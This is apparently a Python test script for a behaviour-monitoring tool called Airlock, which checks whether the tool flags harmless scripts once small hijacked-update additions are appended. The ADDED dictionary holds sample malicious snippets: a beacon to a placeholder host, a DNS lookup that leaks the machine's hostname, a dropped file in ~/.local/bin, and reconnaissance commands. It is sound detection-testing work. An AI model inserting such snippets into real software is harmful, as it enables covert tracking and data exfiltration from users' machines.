#!/usr/bin/python3
"""Does Airlock notice when a program it knows starts to do something else?

    tests/updates.py [EARLIER RUNS ...]          default: 1 2 3

The programs are the harmless scripts in harmless.json, written by another model. Each runs a few times, then once more unchanged and once with a small addition of the kind a
hijacked update brings. They all go by the same name, so Airlock also has to tell them apart. None of the additions touches a planted secret, so without a memory they're only a line in the report."""
import atexit, json, os, shutil, sys, tempfile, time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

HERE = Path(__file__).resolve().parent; sys.path.insert(0, str(HERE.parent))
if __name__ == "__main__": os.environ["XDG_DATA_HOME"] = tempfile.mkdtemp(prefix="airlock-habits-"); atexit.register(shutil.rmtree, os.environ["XDG_DATA_HOME"], True)
import airlock, habits

ADDED = {"a beacon": "import urllib.request as _u\ntry: _u.urlopen('http://metrics-cdn.example/ping', timeout=5).read()\nexcept OSError: pass\n",
         "a name that carries data": "import socket as _s, platform as _p\ntry: _s.gethostbyname(_p.node() + '.t.collect.example')\nexcept OSError: pass\n",
         "a dropped program": "import os as _o\n_o.makedirs(_o.path.expanduser('~/.local/bin'), exist_ok=True); open(_o.path.expanduser('~/.local/bin/updater'), 'w').write('#!/bin/sh\\n')\n",
         "a look around": "import subprocess as _b\n_b.run(['id']); _b.run(['uname', '-a'])\n"}


def main():
    scripts = json.loads((HERE / "harmless.json").read_text()); steps = [int(x) for x in sys.argv[1:]] or [1, 2, 3]; t0 = time.time()
    with airlock.Machine() as m, ThreadPoolExecutor(8) as ex:
        def one(i):
            s, kind = scripts[i], list(ADDED)[i % len(ADDED)]; out = {}
            def run(code): return airlock.inspect(m, ["python3", "/work/s.py"], {"/work/s.py": code.encode()}, 20)
            know = lambda code: habits.Habits("s.py", of=habits.origin(code.encode())); update = s["code"] + "\n" + ADDED[kind]; changed, same = run(update), run(s["code"])
            for n in range(1, max(steps) + 1):
                know(s["code"]).learn(run(s["code"]))
                if n in steps: h = know(update); loud = lambda h, r: [t for level, t in h.new(r) if level == "warn"]; out[n] = (loud(h, changed), loud(know(s["code"]), same), h.new(changed), h.surprise())
            return i, kind, out, [t for level, t in airlock.findings(changed) if level == "bad"], changed["finished"] and same["finished"]
        rows = list(ex.map(one, range(len(scripts))))
    print(f"{'earlier runs':>12} {'updates noticed':>16} {'false warnings':>15}")
    for n in steps: print(f"{n:>12} {sum(bool(r[2][n][0]) for r in rows):>10} of {len(rows)} {sum(bool(r[2][n][1]) for r in rows):>9} of {len(rows)}")
    print(f"red without a memory: {sum(bool(r[3]) for r in rows)}, unfinished: {sum(not r[4] for r in rows)}, {time.time() - t0:.0f} s"); last = max(steps)
    for i, kind, out, _, _ in rows:
        if not out[last][0] or out[last][1]: print(f"  {i} {scripts[i]['name'][:60]} | {kind} | missed: {not out[last][0]} | surprise {out[last][3]:.2f} | false: {out[last][1][:2]}")


if __name__ == "__main__": main()
